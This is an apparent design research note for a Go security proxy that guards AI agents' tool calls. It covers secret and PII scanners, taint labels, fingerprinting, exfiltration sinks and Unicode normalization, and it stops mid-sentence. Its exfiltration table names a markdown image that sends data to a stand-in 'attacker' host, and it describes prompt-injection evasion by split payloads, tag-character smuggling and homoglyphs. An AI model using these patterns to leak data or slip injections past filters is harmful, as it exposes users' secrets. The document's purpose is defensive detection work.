# Deep Dive: Data-Exfiltration Detection, Cross-Call Taint Tracking, and Input Normalization in Go

> Compiled 2026-11-30 for the inline MCP security broker (Go, CPU-only, no runtime internet).
> This is a **niche deep dive** complementing [RESEARCH.md](RESEARCH.md); it does not repeat the general
> prompt-injection survey except where needed for data flow.
> All Go libraries below were checked with the `gh` CLI on 2026-11-30 (repo existence, SPDX license,
> default-branch last-commit date, latest tag). Latency/memory numbers are **engineering estimates**
> unless a primary source is cited, and are marked accordingly. Anything not confirmed from a primary
> source is explicitly marked **uncertain**.

---

## Recommendations for our broker (concrete picks)

- **Embed gitleaks as the secret scanner, not TruffleHog.** `github.com/zricethezav/gitleaks/v8@v8.30.1` is MIT, last default-branch commit 2026-10-23, exposes `NewDetectorDefaultConfig()` + `DetectString`/`DetectBytes`/`DetectContext`, and ships **222 rules** in its generated default config with keyword prefiltering, Shannon-entropy gates (example `entropy = 3.5`), global/rule allowlists, and composite rules since v8.28.0. Source: [gitleaks detect pkg.go.dev](https://pkg.go.dev/github.com/zricethezav/gitleaks/v8/detect), [gitleaks README](https://github.com/gitleaks/gitleaks#readme), [rule count via `cmd/generate/config/main.go`](https://github.com/gitleaks/gitleaks/blob/master/cmd/generate/config/main.go), [MIT license](https://github.com/gitleaks/gitleaks/blob/master/LICENSE).
- **Do not embed TruffleHog as a Go library.** `github.com/trufflesecurity/trufflehog/v3@v3.100.1` is **AGPL-3.0** since v3.0 and its own README says "no guarantees can be made on the stability of the public APIs"; it has **895 detector directories** and >800 secret types, but network verification is impossible offline and AGPL is a poor fit for an open contest broker. Use its *ideas* (keyword prefilter, canary detection, `--filter-entropy 3.0`) rather than its code. Source: [TruffleHog README](https://github.com/trufflesecurity/trufflehog#readme), [Detector interface](https://github.com/trufflesecurity/trufflehog/blob/main/pkg/detectors/detectors.go), [AGPL license change](https://github.com/trufflesecurity/trufflehog/blob/main/LICENSE).
- **Use `hoophq/alcatraz@v0.23.0` as the PII scanner.** MIT, last commit 2026-10-14, **52 entity types across 13 countries**, stdlib-only core, **26 of 53 recognizers checksum-verified** (Luhn, ISO 7064 mod-97 IBAN, **Verhoeff Aadhaar**), and explicit India entities `IN_AADHAAR`, `IN_PAN`, `IN_PASSPORT`, `IN_VEHICLE_REGISTRATION`, `IN_VOTER`, `IN_GSTIN`. Its Presidio-style pipeline is regex → checksum → context scoring → dedup → threshold/allow list. Caveat: pre-1.0, API may change — pin the version. Source: [alcatraz README](https://github.com/hoophq/alcatraz#readme), [entities](https://github.com/hoophq/alcatraz/blob/main/docs/entities.md), [how it works](https://github.com/hoophq/alcatraz/blob/main/docs/how-it-works.md).
- **Add explicit checksum validators for the judges' identifiers.** `github.com/osamingo/checkdigit@v1.1.0` (MIT, last commit 2025-03-28) implements **Luhn, Verhoeff, Damm** — Verhoeff is what UIDAI requires for Aadhaar. Source: [checkdigit README](https://github.com/osamingo/checkdigit#readme), [UIDAI API error 998 guidance](https://www.uidai.gov.in/pu/916-developer-section/data-and-downloads-section.html).
- **Validate Indian phone numbers with `github.com/nyaruka/phonenumbers/v2@v2.1.0`** (MIT, last commit 2026-11-23): Go port of Google libphonenumber, `Parse(number, "IN")` + `IsValidNumber`. Source: [phonenumbers README](https://github.com/nyaruka/phonenumbers#readme), [tags](https://github.com/nyaruka/phonenumbers/tags).
- **PAN validation is format-only.** Income Tax India defines PAN as `AAAAA9999A` with the 4th character from `{A,B,C,F,G,H,J,L,P,T}` and the 10th an alphabetic check digit; **the check-digit algorithm is not officially published** — validate shape + entity class only and mark checksum verification **uncertain**. Source: [Income Tax India PAN formation FAQ](https://www.incometaxindia.gov.in/w/how-pan-is-formed-and-how-it-gets-its-unique-identity-).
- **Do not ship a heavyweight NER in v1.** The measured CPU comparison is regex **0.20 ms / 88.9% recall**, Presidio **37.6 ms / 100%**, fast spaCy-NER+regex hybrid **13.5 ms / 100%** on 523-char synthetic resumes. Use Alcatraz regex+checksum plus a known-entity rule; escalate to NER only for unseen PERSON names. Source: [Redacting Personal Data, 2026](https://arxiv.org/html/2611.07633v1), [Presidio analyzer docs](https://microsoft.github.io/presidio/analyzer/).
- **If PERSON NER becomes necessary, use `knights-analytics/hugot@v0.9.0`** (Apache-2.0, last commit 2026-11-24) with a `TokenClassificationPipeline` ONNX export such as `dslim/bert-base-NER-uncased`; alternatively `github.com/yalue/onnxruntime_go` (MIT, last commit 2026-10-23). Recall on Indian names is **uncertain** — benchmark locally. Source: [hugot](https://github.com/knights-analytics/hugot#readme), [yalue/onnxruntime_go](https://github.com/yalue/onnxruntime_go), [BERT-NER ONNX example](https://github.com/mackross/gonnx/tree/main/examples/bert_ner).
- **Attach a capability label to every tool result:** `{source, classification, allowed_readers, taint}` — exactly CaMeL's design (provenance = User / CaMeL / tool+inner source; readers = `Public` singleton or a set of users). Source: [CaMeL §5.3](https://arxiv.org/html/2503.18813v2).
- **Use a FIDES-style product lattice for propagation:** confidentiality join = **intersection of readers**, integrity join = **union of possible writers**; tool-result label = join of all read variables + tool label + argument labels; LLM responses inherit the join of all inputs. Source: [FIDES §4.1–4.2, Algorithm 4](https://arxiv.org/html/2505.23643v1).
- **For partial-copy detection use winnowing over 5-gram rolling hashes**, not modulo sampling: `w = t-k+1` guarantees detection of any shared substring of length ≥ `t`, with fingerprint density `2/(w+1)` (within 33% of the lower bound `1.5/(w+1)`); use *robust winnowing* tie-breaking for low-entropy strings. Source: [Schleimer, Wilkerson & Aiken, SIGMOD 2003](https://dl.acm.org/doi/pdf/10.1145/872757.872770).
- **For reordered/lightly-edited copies add 64-bit SimHash** (`mfonda/simhash`, MIT, no tagged release — pin commit `79f94a11`), Hamming distance ≤3 as the near-duplicate threshold (**threshold is an engineering estimate**); or MinHash Jaccard (`dgryski/go-minhash`, MIT, pin `ad340ca0`) with k≈400 for ±0.05 error. Source: [Charikar STOC 2002](https://dl.acm.org/doi/pdf/10.1145/509907.509965), [MinHash error analysis](https://en.wikipedia.org/wiki/MinHash), [mfonda/simhash](https://github.com/mfonda/simhash), [dgryski/go-minhash](https://github.com/dgryski/go-minhash).
- **Use `github.com/bits-and-blooms/bloom/v3@v3.7.2` (BSD-2-Clause) only as a fast prefilter**, never as the security decision: it uses non-cryptographic murmurhash, is unsynchronized, and a Bloom false positive would become a false block. Confirm hits with an exact SHA-256/winnowing set. Source: [bloom README](https://github.com/bits-and-blooms/bloom#readme).
- **Normalize with `golang.org/x/text@v0.44.0` `norm.NFKC.String()`** (BSD-3-Clause, last commit 2026-11-17, Unicode tables v17.0.0), using `QuickSpanString` as the ASCII fast path; NFKC does **not** remove zero-width chars or map Cyrillic homoglyphs, so screen a copy rather than rewriting forwarded text. Source: [pkg.go.dev norm](https://pkg.go.dev/golang.org/x/text/unicode/norm), [OWASP LLM Injection Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/LLM_Prompt_Injection_Prevention_Cheat_Sheet.html).
- **Map homoglyphs with `github.com/eskriett/confusables` (MIT, last commit 2025-09-10)** `ToSkeleton`/`IsConfusable`, or `github.com/mtibben/confusables` (BSD-3-Clause, last commit 2021-02-01) `Skeleton`/`Confusable`; use skeletons **for comparison only**, never as displayed/normalized text, and pin the Unicode data version. Source: [UTS #39 §4](https://www.unicode.org/reports/tr39/), [eskriett/confusables](https://github.com/eskriett/confusables), [mtibben/confusables](https://github.com/mtibben/confusables).
- **Strip Unicode format characters (`unicode.Cf`, bidi controls, U+E0000–U+E007F tag chars) and recursively decode with hard caps: depth ≤3, decoded size ≤64 KiB, per-token budget.** There is **no `encoding/rot13` in Go stdlib** (verified with Go 1.27.3), so implement ROT13 via `strings.Map`. gitleaks already supports native recursive percent/hex/base64 decoding via `MaxDecodeDepth`. AWS shows single-pass tag-char stripping can be bypassed by UTF-16 surrogate interleaving; Go strings are UTF-8 so that specific trick does not apply, but strip tag chars iteratively and flag rather than silently rewrite. Source: [UTS #39 §3.3](https://www.unicode.org/reports/tr39/), [gitleaks README — Decoding](https://github.com/gitleaks/gitleaks#decoding), [AWS Security Blog — Unicode character smuggling](https://aws.amazon.com/blogs/security/defending-llm-applications-against-unicode-character-smuggling/).
- **Match typoglycemia with the OWASP rule** — same length, same first/last letter, interior letters an anagram — plus a Damerau-Levenshtein budget (`github.com/agnivade/levenshtein`, MIT, last commit 2026-10-17) on words ≥5 chars, and **phrase-level** matching only; a single fuzzy word must never block. Source: [OWASP Cheat Sheet — Typoglycemia](https://cheatsheetseries.owasp.org/cheatsheets/LLM_Prompt_Injection_Prevention_Cheat_Sheet.html), [agnivade/levenshtein](https://github.com/agnivade/levenshtein).
- **Cover all exfil sinks in one deterministic "sink check"**: external email `to/cc/bcc/subject/body/attachment`, URL query/fragment/subdomain (DNS), markdown images `![](url)`, webhooks/pastebins, storage share links, file writes, and tool calls to unrelated tools. Invariant expresses exactly this as `(out: ToolOutput) -> (call: ToolCall)` + `secrets(out.content)` + sink predicate. Source: [Invariant Guardrails reference](https://github.com/invariantlabs-ai/docs/blob/main/docs/mcp-scan/guardrails-reference.md), [OWASP LLM01 scenarios](https://genai.owasp.org/llmrisk/llm01-prompt-injection/), [Google agent-security summary](https://simonwillison.net/2025/Jun/15/ai-agent-security/).
- **Budget target (engineering estimate, must benchmark):** normalization+decode ≤1–3 ms, gitleaks scan ≤0.2–3 ms/KB, Alcatraz PII ≤1–3 ms, taint/fingerprint lookup ≤1 ms, i.e. DLP total p50 ≈5–10 ms and p99 ≈20–40 ms on 4 vCPU; keep the whole broker under the 30 s cap. Source for the scanner lower bound: [Redacting Personal Data 2026](https://arxiv.org/html/2611.07633v1); all other figures are our estimates.

---

## 1. Secret detection in Go: gitleaks vs TruffleHog

### 1.1 gitleaks as a library — the recommended embed

The Go module is `github.com/zricethezav/gitleaks/v8` (the GitHub repo was renamed to
`gitleaks/gitleaks`, but the module path is unchanged). Latest tag **v8.30.1**, MIT,
default-branch last commit **2026-10-23** (verified via `gh api`).
Source: [pkg.go.dev detect](https://pkg.go.dev/github.com/zricethezav/gitleaks/v8/detect),
[repo](https://github.com/gitleaks/gitleaks), [release tags](https://github.com/gitleaks/gitleaks/tags).

The library API is small and proxy-friendly (short illustrative snippet only):

```go
d, err := detect.NewDetectorDefaultConfig()
d.MaxDecodeDepth = 3
findings := d.DetectString(toolArg)                       // string in, []report.Finding out
// for a timeout: d.DetectContext(ctx, detect.Fragment{Raw: toolArg}) // Raw is a string
// finding.RuleID, finding.Secret, finding.Entropy, finding.Tags
```

`DetectString`, `DetectBytes`, `DetectContext`, `DetectReader` and `StreamDetectReader`
are all exported; `Fragment` and `RemoteInfo` are deprecated aliases for `sources.*`
in v8 and will change in v9. Source: [detect package index](https://pkg.go.dev/github.com/zricethezav/gitleaks/v8/detect), [sources.Fragment definition](https://github.com/gitleaks/gitleaks/blob/master/sources/fragment.go).

**Rule count and false-positive machinery.** The generated default config lists **222**
`rules.*()` entries in `cmd/generate/config/main.go` (counted via `gh api`), across 132
rule-generator files. Each rule can specify:

| Mechanism | What it does | Source |
|---|---|---|
| `keywords` | Pre-regex literal substring check; skips most content cheaply (since v8.6.0) | [README](https://github.com/gitleaks/gitleaks#configuration) |
| `secretGroup` + `entropy` | Shannon entropy gate on the captured secret only (example threshold 3.5) | [README](https://github.com/gitleaks/gitleaks#configuration) |
| `[[rules.allowlists]]` | Rule-level allowlists by commit/path/stopword/regex; `condition = "OR"`/`"AND"`, `regexTarget = secret|match|line` (v8.21.0+) | [README](https://github.com/gitleaks/gitleaks#configuration) |
| `[[allowlists]]` | Global allowlists, `targetRules` to scope a common allowlist (v8.25.0+) | [README](https://github.com/gitleaks/gitleaks#configuration) |
| `[[rules.required]]` | Composite rules with `withinLines`/`withinColumns` proximity (v8.28.0, experimental) | [README](https://github.com/gitleaks/gitleaks#configuration) |
| `gitleaks:allow` / `.gitleaksignore` | Inline suppression / fingerprint suppression | [README](https://github.com/gitleaks/gitleaks#configuration) |
| `--max-decode-depth` | Recursive percent / hex (≥32 chars) / base64 (≥16 chars) decoding; adds tags `decoded:<encoding>`, `decode-depth:<depth>` | [README — Decoding](https://github.com/gitleaks/gitleaks#decoding) |

**Supply-chain caveat.** The README states gitleaks is "feature complete", will receive
security patches only, and the author is shifting focus to a project called Betterleaks
(**uncertain**: no `gitleaks/betterleaks` repo existed at verification time). Pin v8.30.1
and monitor. Source: [gitleaks README header](https://github.com/gitleaks/gitleaks#readme).

**Latency.** No primary per-KB benchmark was found for library mode (**uncertain**). The
detector has a `SlowWarningThreshold = 5 * time.Second` for file scans, which is not a
per-call SLA. Our estimate of ~0.2–3 ms per KB on 4 vCPU is consistent with the general
"regex + entropy is cheap" design ([gitleaks blog "Regex is (almost) all you need"](https://lookingatcomputer.substack.com/p/regex-is-almost-all-you-need))
but **must be measured with our own 26-tool payloads**.

### 1.2 TruffleHog — useful patterns, wrong licence for embedding

Latest tag **v3.100.1**, AGPL-3.0, default-branch last commit **2026-11-24**, **895**
detector directories (counted via `gh api`), README claims "over 800 secret types".
Source: [TruffleHog README](https://github.com/trufflesecurity/trufflehog#readme),
[detectors source](https://github.com/trufflesecurity/trufflehog/blob/main/pkg/detectors/detectors.go).

- Detector interface: `FromData(ctx, verify bool, data []byte) ([]Result, error)`, plus
  `Keywords() []string` (union prefilter) and `Type()`. `verify=false` avoids network.
  Source: [detectors.go](https://github.com/trufflesecurity/trufflehog/blob/main/pkg/detectors/detectors.go).
- FP handling: `PrefixRegex` keeps a keyword within 40 chars of the capture;
  `CleanResults` keeps verified results or a single unverified one; `--filter-entropy`
  starts at **3.0** for unverified results; `trufflehog:ignore` comments; custom detectors
  need regex + keyword and support entropy/exclude-word filters. Source: [README](https://github.com/trufflesecurity/trufflehog#readme), [detectors.go](https://github.com/trufflesecurity/trufflehog/blob/main/pkg/detectors/detectors.go).
- Honest limitation in their own source: `KeyIsRandom` has a TODO — "Shannon entropy did not work well." Source: [detectors.go](https://github.com/trufflesecurity/trufflehog/blob/main/pkg/detectors/detectors.go).
- Built-in canary-token detection exists (canarytokens.org) — we can replicate this with
  our own seeded canaries instead. Source: [README — Canary detection](https://github.com/trufflesecurity/trufflehog#readme).
- Library use is explicitly discouraged: "in heavy development and no guarantees can be
  made on the stability of the public APIs"; AGPL-3.0 since v3.0. Source: [README](https://github.com/trufflesecurity/trufflehog#readme).

**Verdict table.**

| Criterion | gitleaks v8.30.1 | TruffleHog v3.100.1 |
|---|---|---|
| License | MIT ✅ | AGPL-3.0 ⚠️ (network copyleft) |
| Rules/types | 222 rules | 895 detectors / >800 types |
| Go library API | Stable, documented | Explicitly unstable |
| Offline use | Yes | Yes with `verify=false` (loses main value) |
| Entropy gate | Yes, per `secretGroup` | Yes, `--filter-entropy 3.0` for unverified |
| Allowlists | Global + rule + fingerprints | `trufflehog:ignore`, exclude words |
| Recursive decoding | Built in (`MaxDecodeDepth`) | Decoders in engine |
| Decision | **Embed** | **Study only** |

---

## 2. PII detection in Go (with Indian identifiers)

### 2.1 The recognizer design to copy (Presidio)

Presidio's analyzer composes `AnalyzerEngine`, `RecognizerRegistry`, pluggable
`EntityRecognizer`s (notably `PatternRecognizer` = regex + context words + validators),
a `NlpEngine` (spaCy/Stanza/Transformers), and a `ContextAwareEnhancer` that boosts a
match when nearby lemmas/phrases support it. Each `RecognizerResult` carries
`entity_type`, `score`, `start`, `end`. Source: [Presidio analyzer docs](https://github.com/microsoft/presidio/blob/main/docs/analyzer/index.md).

Alcatraz already implements this seam in Go (`analyzer/`: Result, PatternRecognizer,
Registry, Engine, allow list, ContextEnhancer, NlpEngine seam) — so we copy the
*architecture* by simply adopting it rather than reimplementing Presidio in Go.
Source: [alcatraz README](https://github.com/hoophq/alcatraz#readme).

### 2.2 Measured precision/recall trade-off

| Approach | Latency (measured, 523-char resumes) | Recall | Source |
|---|---|---|---|
| Regex only | 0.20 ms | 88.9% | [Redacting Personal Data 2026](https://arxiv.org/html/2611.07633v1) |
| Presidio full | 37.6 ms | 100% | [same](https://arxiv.org/html/2611.07633v1) |
| Presidio PERSON-only NER hybrid | 30.2 ms | 100% | [same](https://arxiv.org/html/2611.07633v1) |
| Fast hybrid (spaCy NER component + regex) | 13.5 ms | 100% | [same](https://arxiv.org/html/2611.07633v1) |

The paper's practical recipe is: known-entity rule for the subject we already know,
regex for structured IDs, NER only for unseen PERSON names, a stop-list to avoid masking
business terms, and numbered placeholders so the model can still distinguish people.
Source: [§4.1](https://arxiv.org/html/2611.07633v1).

### 2.3 Indian identifiers — exact rules

| ID | Rule | Verified? | Source |
|---|---|---|---|
| Aadhaar | Exactly 12 digits; last digit is a Verhoeff checksum; "not every 12-digit number is Aadhaar" | Yes (UIDAI) | [UIDAI error 998](https://www.uidai.gov.in/pu/916-developer-section/data-and-downloads-section.html), [UIDAI handbook §7](https://www.uidai.gov.in/images/LR_Aadhaar_Handbook_2026.pdf) |
| PAN | `AAAAA9999A`; chars 1–3 alphabetic series; char 4 ∈ `{A,B,C,F,G,H,J,L,P,T}`; char 5 first letter of surname/entity; chars 6–9 = 0001–9999; char 10 alphabetic "check digit" | Format yes; **check-digit algorithm uncertain** | [Income Tax India](https://www.incometaxindia.gov.in/w/how-pan-is-formed-and-how-it-gets-its-unique-identity-) |
| Indian mobile | `+91` / national numbers — parse with libphonenumber region `IN` | Yes | [phonenumbers](https://github.com/nyaruka/phonenumbers#readme) |
| Credit/debit card | Luhn | Yes | [osamingo/checkdigit](https://github.com/osamingo/checkdigit#readme) |
| IBAN | ISO 7064 mod-97 | Yes | [alcatraz entities](https://github.com/hoophq/alcatraz/blob/main/docs/entities.md) |

Alcatraz's India coverage is `IN_AADHAAR` (checksum ✓), `IN_PAN`, `IN_PASSPORT`,
`IN_VEHICLE_REGISTRATION`, `IN_VOTER`, `IN_GSTIN`. Source: [alcatraz entities.md](https://github.com/hoophq/alcatraz/blob/main/docs/entities.md).

**Alcatraz pipeline** (cheap shortcuts matter for our p50): skip patterns whose required
byte class (digit, `@`, `:`) is absent; share one scan for identical regex sources; one
pass for all `\b\d{n}\b` national IDs; validator promotes score to 1.0 or drops the
finding; context words raise score; same-type overlaps deduped; different types never
suppress each other; byte offsets (not runes). Source: [how-it-works.md](https://github.com/hoophq/alcatraz/blob/main/docs/how-it-works.md).

### 2.4 Go NER options (optional layer)

| Library | Version / pin | License | Last commit | Note | Source |
|---|---|---|---|---|---|
| `knights-analytics/hugot` | v0.9.0 | Apache-2.0 | 2026-11-24 | `TokenClassificationPipeline`, pure-Go/ORT/XLA backends; entity-level F1 evaluation | [repo](https://github.com/knights-analytics/hugot#readme) |
| `yalue/onnxruntime_go` | no tag, pin `75993804` | MIT | 2026-10-23 | cgo ORT bindings; generic | [repo](https://github.com/yalue/onnxruntime_go) |
| `tsawler/prose/v3` | no tag, pin `66f3852f` | MIT | 2025-08-27 | Pure Go, 16 entity types, fork of archived `jdkato/prose`; small community (13 stars) | [repo](https://github.com/tsawler/prose#readme) |
| `mackross/gonnx` | no tag, pin `807a522c` | **none declared** | 2026-06-03 | Bundled BERT-NER, no cgo; 2 stars — **uncertain**, do not ship | [repo](https://github.com/mackross/gonnx#readme) |

Recommendation: skip NER in v1; add `hugot` + `dslim/bert-base-NER-uncased` ONNX only
behind a flag if PERSON recall on Indian names proves inadequate. This is **uncertain**:
that model is Englishcentric and we found no primary benchmark on Indian names.
Source: [BERT-NER ONNX example](https://github.com/mackross/gonnx/tree/main/examples/bert_ner).

---

## 3. Classification-label-aware DLP and fingerprinting

### 3.1 Labels

Map the contest's Public/Internal/Confidential/Restricted classes onto two lattices:

- **Confidentiality**: powerset of authorized readers; join = **intersection**.
  A Restricted result gets a small reader set; mixing two Confidential results shrinks it.
- **Integrity**: powerset of possible writers; join = **union** (tool results from the
  public web are low integrity; user prompt is high integrity).

Product lattice top is `(untrusted, confidential)`, bottom `(trusted, public)`.
Policy check before a tool call: (1) consequential actions require trusted integrity;
(2) confidentiality requires every channel reader to be in the data's reader set.
Source: [FIDES §4.1 and §4.3](https://arxiv.org/html/2505.23643v1).

CaMeL's simpler equivalent is a capability `{provenance, allowed_readers}` per value;
a `send_email` to a recipient outside the document's allowed readers is blocked or
requires approval. Source: [CaMeL §5.3](https://arxiv.org/html/2503.18813v2).

### 3.2 Fingerprinting techniques and Go implementations

| Technique | Detects | Complexity | Go library (verified 2026-11-30) | License / last commit | Source |
|---|---|---|---|---|---|
| Exact SHA-256 of canonical value | Verbatim copy, any length | O(n) hash, O(1) lookup | stdlib `crypto/sha256` | — | [CaMeL capabilities](https://arxiv.org/html/2503.18813v2) |
| Rolling hash / Rabin–Karp | O(1) slide to next k-gram | O(n) preprocess | implement with `hash/fnv` or `cespare/xxhash@v2` (MIT, last commit 2024-07-03) | MIT | [Rabin–Karp](https://en.wikipedia.org/wiki/Rabin%E2%80%93Karp_algorithm), [xxhash](https://github.com/cespare/xxhash) |
| Winnowing (MOSS) | **Guaranteed** partial copy ≥ `w+k-1`; order-insensitive selection | density `2/(w+1)` | implement in ~40 LOC (monotonic deque) | — | [Schleimer et al. 2003](https://dl.acm.org/doi/pdf/10.1145/872757.872770) |
| MinHash (Jaccard) | Reordered / subset shingle sets | O(n·k) sig, error O(1/√k); k=400 → ±0.05 | `dgryski/go-minhash` (pin `ad340ca0`), `ekzhu/minhash-lsh` (pin `faac2c63`) | MIT / 2019 | [MinHash](https://en.wikipedia.org/wiki/MinHash), [go-minhash](https://github.com/dgryski/go-minhash), [minhash-lsh](https://github.com/ekzhu/minhash-lsh) |
| SimHash (cosine/angle LSH) | Near-duplicate, 64-bit sketch; Hamming distance | O(n) features, O(1) compare | `mfonda/simhash` (pin `79f94a11`) | MIT / 2015 | [Charikar 2002](https://dl.acm.org/doi/pdf/10.1145/509907.509965), [simhash](https://github.com/mfonda/simhash) |
| Bloom filter per session | Fast "could this value be tainted?" prefilter | `NewWithEstimates(n, fp)` | `bits-and-blooms/bloom/v3@v3.7.2` | BSD-2-Clause / 2026-11-19 | [bloom README](https://github.com/bits-and-blooms/bloom#readme) |

**Winnowing parameters for the broker (engineering estimates):** k = 5 tokens (or 20
chars for IDs), w = 5 ⇒ guaranteed detection of any copied span ≥9 tokens; expected
fingerprints ≈ `2n/6 ≈ 33%` of k-grams, so a 10 KB result stores ≈1–2k 8-byte hashes
(≤16 KiB). Verify on our tool outputs; the paper's density is asymptotic.
Source: [Schleimer et al.](https://dl.acm.org/doi/pdf/10.1145/872757.872770).

**Bloom caveat:** `bits-and-blooms/bloom` uses murmurhash (non-cryptographic) and is not
goroutine-safe for concurrent writes; wrap in a mutex/owner goroutine, size for the full
session's expected value count, and confirm any positive with an exact map. A Bloom FP
would otherwise cause a false block and hurt the 15% benign score. Source: [bloom README](https://github.com/bits-and-blooms/bloom#readme).

**Paraphrase detection is not solved by MinHash/SimHash.** They detect set/cosine
similarity of shingle features, not semantic restatement; true paraphrase needs embeddings
(see the embedding layer in [RESEARCH.md §3](RESEARCH.md)). Treat paraphrase coverage as
**uncertain** and rely on deterministic flow checks instead. Source: [Charikar 2002](https://dl.acm.org/doi/pdf/10.1145/509907.509965), [MinHash](https://en.wikipedia.org/wiki/MinHash).

---

## 4. Cross-call taint tracking in a proxy

### 4.1 What is actually observable

A proxy sees `ToolCall(function, arguments)` and `ToolOutput(content)` events — exactly
Invariant's trace model. Source: [Invariant trace model](https://github.com/invariantlabs-ai/docs/blob/main/docs/mcp-scan/guardrails-reference.md).

CaMeL and FIDES assume control of the planner/interpreter, which a pure MCP proxy does
not have. Our **practical approximation** therefore uses conservative label joins and
value matching rather than a full data-flow graph:

1. **On every tool result**, assign `label = join(tool classification, argument labels,
   source integrity)` and store the raw result plus derived values in a per-session
   `TaintLedger`. (FIDES Algorithm 4 uses exactly this join for result and datastore
   variables.) Source: [FIDES Algorithm 4](https://arxiv.org/html/2505.23643v1).
2. **Extract salient values**: gitleaks findings, Alcatraz PII findings, all numeric
   identifiers (Aadhaar/PAN/card/IBAN/phone), email addresses, URLs, long random-looking
   tokens (entropy > 3.5), and winnowing fingerprints of the normalized text.
   Source: [gitleaks README](https://github.com/gitleaks/gitleaks#configuration), [alcatraz how-it-works](https://github.com/hoophq/alcatraz/blob/main/docs/how-it-works.md).
3. **On every outbound tool call**, normalize+decode all argument strings, then check
   (a) exact SHA-256 of any tainted value, (b) substring containment of tainted spans
   of length ≥ k, (c) winnowing fingerprint overlap, (d) secret/PII detectors. Any hit
   whose sink is "external" triggers ALLOW WITH MONITORING / STEP-UP / BLOCK by risk tier.
   Source: [Invariant flow rules](https://github.com/invariantlabs-ai/docs/blob/main/docs/mcp-scan/guardrails-reference.md).
4. **Split payloads**: accumulate fragments across calls and fields in a session-level
   buffer; test concatenations of fragments with the same label (bounded to, say, 8
   fragments and 8 KiB to keep cost bounded — engineering estimate). OWASP LLM01 scenario
   6 is precisely a split payload across a resume. Source: [OWASP LLM01](https://genai.owasp.org/llmrisk/llm01-prompt-injection/).
5. **Light transformations**: run the check on raw, NFKC, confusable-skeleton, case-folded,
   whitespace-collapsed, and recursively decoded views; also test reversed strings and
   base64/URL-encoded forms. Source: [UTS #39](https://www.unicode.org/reports/tr39/), [OWASP Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/LLM_Prompt_Injection_Prevention_Cheat_Sheet.html).

### 4.2 What the literature says about propagation

- **CaMeL** keeps a dependency graph: `c = a + b` makes `c` depend on both `a` and `b`;
  in STRICT mode a conditional/loop test is also a dependency (closing some side
  channels). Policies are checked against a value's full recursive dependency closure
  before each tool call. Source: [CaMeL §5.4](https://arxiv.org/html/2503.18813v2).
- **FIDES** attaches labels to every node in the tool-result JSON tree (a label on a node
  applies to all descendants), propagates LLM-response labels as the join of all inputs,
  and admits only **explicit secrecy** — implicit flows/timing remain out of scope.
  Source: [FIDES §4.1–4.4](https://arxiv.org/html/2505.23643v1).
- **Invariant** expresses the same idea declaratively: `(out: ToolOutput) -> (call:
  ToolCall)` with `secrets(out.content)` and a sink predicate; `pii(out.content,
  ["CREDIT_CARD"])`; `~>` for direct succession; `count(min=N)` for retry loops.
  Source: [Invariant Guardrails reference](https://github.com/invariantlabs-ai/docs/blob/main/docs/mcp-scan/guardrails-reference.md).

**Known gap:** a proxy cannot observe the LLM's internal data flow, so taint can be
under-approximated when the model recombines values in ways that don't literally appear
in arguments. CaMeL explicitly lists text-to-text manipulation without data flow as a
non-goal. Source: [CaMeL §3.1](https://arxiv.org/html/2503.18813v2). Document this.

---

## 5. Exfiltration channels to cover

| Channel | Where to look in the tool call | Policy signal | Source |
|---|---|---|---|
| External email | `to`, `cc`, `bcc`, `subject`, `body`, attachment path/content | Recipient domain not in internal allowlist + tainted body | [Invariant example](https://github.com/invariantlabs-ai/docs/blob/main/docs/mcp-scan/guardrails-reference.md) |
| URL query / fragment / path / subdomain (DNS exfil) | any `http(s)://` string, URL-encoded payload, long random subdomain | Host not allowlisted; query/fragment contains tainted span | [Google agent-security summary](https://simonwillison.net/2025/Jun/15/ai-agent-security/), [OWASP LLM01](https://genai.owasp.org/llmrisk/llm01-prompt-injection/) |
| Markdown image / HTML image tag | `![](https://attacker/?d=...)`, `<img src=...>` | Any remote image URL with data in query | [OWASP LLM01 scenario 2](https://genai.owasp.org/llmrisk/llm01-prompt-injection/) |
| Webhook / pastebin / form POST | `curl`, `requests.post`, `fetch`, webhook URLs | Destination domain vs allowlist; secret/PII in body | [TruffleHog webhook custom detectors](https://github.com/trufflesecurity/trufflehog#readme) |
| Storage share link / file write | `file_write(path, content)`, `share(link)`, `upload` | Tainted content + external/shareable destination | [Invariant flow rules](https://github.com/invariantlabs-ai/docs/blob/main/docs/mcp-scan/guardrails-reference.md) |
| Tool args to unrelated tool | any cross-tool argument carrying a tainted value | `(out) -> (call)` with mismatched tool class | [CaMeL §5.2](https://arxiv.org/html/2503.18813v2) |
| Inter-agent message / commit message / chat | message body, commit message, ticket comment | Tainted value + recipient outside reader set | [Google agent-security summary](https://simonwillison.net/2025/Jun/15/ai-agent-security/) |

Allowlisting is a policy input, not a hard-coded list: internal domains (e.g.
`*.company.test`, `@company.test`) come from env-var config and the per-agent policy file,
and are hot-reloadable. Invariant uses a regex recipient allowlist in its rules and
expresses "anything not matching internal domain" as a negative predicate.
Source: [Invariant tool-call guardrails](https://github.com/invariantlabs-ai/docs/blob/main/docs/mcp-scan/guardrails-reference.md).

The "lethal trifecta" (private data + untrusted content + external communication) is the
combination our sink check must break. Source: [Willison](https://simonw.substack.com/p/the-lethal-trifecta-for-ai-agents).

---

## 6. Normalization / de-obfuscation pipeline in Go

### 6.1 Recommended order (limits first, then decode, then Unicode, then match)

1. **Caps before work.** Reject or truncate inputs >256 KiB; decoding depth ≤3; total
   decoded bytes ≤64 KiB; per-view budget. OWASP explicitly says "limit input length
   before normalization, decoding, and matching". Source: [OWASP Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/LLM_Prompt_Injection_Prevention_Cheat_Sheet.html).
2. **Recursive transport decoding.** `net/url.QueryUnescape`/`PathUnescape`,
   `encoding/base64.StdEncoding`/`RawStdEncoding`, `encoding/hex`, `html.UnescapeString`,
   `strconv.Unquote` for `\uXXXX` escapes, and a custom `strings.Map` ROT13 (**no
   `encoding/rot13` in Go stdlib — verified with go1.27.3**). gitleaks can do
   percent/hex/base64 natively via `MaxDecodeDepth`. Source: [gitleaks Decoding](https://github.com/gitleaks/gitleaks#decoding), [Go net/url](https://pkg.go.dev/net/url).
3. **NFKC/NFC.** `norm.NFKC.String(s)` with `norm.NFKC.QuickSpanString(s)` as the ASCII
   fast path and `IsNormalString` for skip checks. NFKC folds fullwidth/ligature forms
   but does **not** remove zero-width characters or cross-script homoglyphs; the Unicode
   standard warns against blindly compatibility-normalizing arbitrary text — keep the
